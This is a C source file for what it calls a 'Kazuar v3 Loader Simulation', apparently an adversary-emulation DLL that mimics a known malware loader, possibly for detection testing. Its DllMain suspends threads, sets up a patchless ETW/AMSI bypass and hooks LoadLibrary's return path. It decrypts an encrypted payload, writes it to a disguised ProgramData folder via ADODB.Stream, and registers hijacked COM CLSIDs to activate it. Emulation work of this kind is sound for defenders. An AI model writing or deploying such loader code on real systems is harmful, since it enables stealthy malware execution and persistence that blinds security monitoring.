// dllmain.c — Kazuar v3 Loader Simulation Entry Point
#include "global.h"

#define STAGING_DIR   L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers"
#define PAYLOAD_NAME  L"jtjdypzmb.yqg"
#define PAYLOAD_PATH  STAGING_DIR L"\\" PAYLOAD_NAME

void ExecuteStage1Payload(void) {
    DebugLog("[Stage1] === COM Payload Operations ===");

#ifdef ENABLE_DECRYPT_PAYLOAD
    // Step A: Decrypt payload in memory
    BYTE* pDecrypted = NULL;
    DWORD cbDecrypted = 0;
    WCHAR wszPath[MAX_PATH];
    GetModuleFileNameW(NULL, wszPath, MAX_PATH);
    WCHAR* p = wcsrchr(wszPath, L'\\');
    if (p) wcscpy_s(p + 1, MAX_PATH - (p - wszPath + 1), L"encrypted_payload.bin");
    DecryptPayloadFile(wszPath, &pDecrypted, &cbDecrypted);
#endif

#ifdef ENABLE_WMI_REGISTRY
    // Step B: Copy ADODB.Stream reg via WMI
    CopyADODBStreamRegistration();
#endif

#ifdef ENABLE_COM_FOLDER
    // Step C: Create staging folder via Shell COM
    CreateFolderViaCOM(L"C:\\ProgramData", L"WindowsSupport");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport", L"Packages");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport\\Packages", L"Drivers");
#endif

#ifdef ENABLE_ADODB_WRITE
    // Step D: Write payload via ADODB.Stream
    {
#ifdef ENABLE_DECRYPT_PAYLOAD
        if (pDecrypted && cbDecrypted > 0) {
            WriteFileViaADODB(PAYLOAD_PATH, pDecrypted, cbDecrypted);
        } else
#endif
        {
            const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
            WriteFileViaADODB(PAYLOAD_PATH, marker, sizeof(marker));
        }
    }
#endif

#ifdef ENABLE_WMI_REGISTRY
    // Step E: Register 3 COM CLSIDs via WMI
    RegisterCOMClass(L"{D6BCEDD7-8E53-4769-9826-24954C975AAC}", PAYLOAD_PATH);
    RegisterCOMClass(L"{045CE7DB-2160-4067-BB86-0D54E20FA95D}", PAYLOAD_PATH);
    RegisterCOMClass(L"{5806CA31-7A57-4125-AC69-4D597BD5FE38}", PAYLOAD_PATH);
#endif

#ifdef ENABLE_COM_ACTIVATE
    // Step F: Activate COM classes
    ActivateCOMClasses();
#endif

#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted) FreeDecryptedPayload(pDecrypted);
#endif

    DebugLog("[Stage1] === Done ===");
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason != DLL_PROCESS_ATTACH)
        return TRUE;

    DebugLog("====== Kazuar v3 Loader — Stage 1 ======");

    // Step 0: Suspend threads
#ifdef ENABLE_THREAD_SUSPEND
    SuspendOtherThreads();
#endif

    // Step 1: Patchless ETW/AMSI bypass
#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
    BOOL bEtw = FALSE, bAmsi = FALSE;
#ifdef ENABLE_ETW_BYPASS
    bEtw = TRUE;
#endif
#ifdef ENABLE_AMSI_BYPASS
    bAmsi = TRUE;
#endif
    SetupPatchlessBypass(bEtw, bAmsi);
#endif

    // Step 2: Control Flow Redirection
#ifdef ENABLE_CONTROL_FLOW_REDIRECT
    TargetFunction();
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    if (!g_pTargetAddress) goto done;

    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    if (!g_pReturnLoadLibrary) goto done;

    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    if (!g_lpSavedBytes) goto done;

    HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress);
#else
    ExecuteStage1Payload();
#endif

done:
#ifdef ENABLE_THREAD_SUSPEND
    ResumeOtherThreads();
#endif

    DebugLog("====== Stage 1 done ======");
    return TRUE;
}
